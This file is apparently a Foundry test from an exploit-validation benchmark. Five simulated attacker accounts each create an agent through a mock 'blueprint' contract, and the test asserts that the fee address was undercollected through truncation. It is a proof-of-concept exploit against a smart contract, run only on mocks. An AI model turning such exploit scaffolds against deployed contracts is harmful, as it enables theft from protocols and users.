// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9118_L08_r1 is ExhibitHarness {
    address constant FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 150);
    }

    function _attackerCreate(uint256 pk, bytes32 pid) private {
        address a = vm.addr(pk);
        mockToken.mint(a, 1000);
        vm.startPrank(a);
        mockToken.approve(address(blueprint), 1000);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(FEE);
        _setupPayment();

        uint256 n = 5;
        uint256 expectedPer = 150;
        for (uint256 i = 0; i < n; i++) {
            uint256 pk = 0x1000 + i;
            address a = vm.addr(pk);
            _attacker(a);
            bytes32 pid = keccak256(abi.encodePacked("proj", i));
            _attackerCreate(pk, pid);
        }

        uint256 received = mockToken.balanceOf(FEE);
        // Harmful outcome claimed: protocol undercollects due to truncation.
        assertLt(received, expectedPer * n, "no underpayment: full cost collected");
    }
}
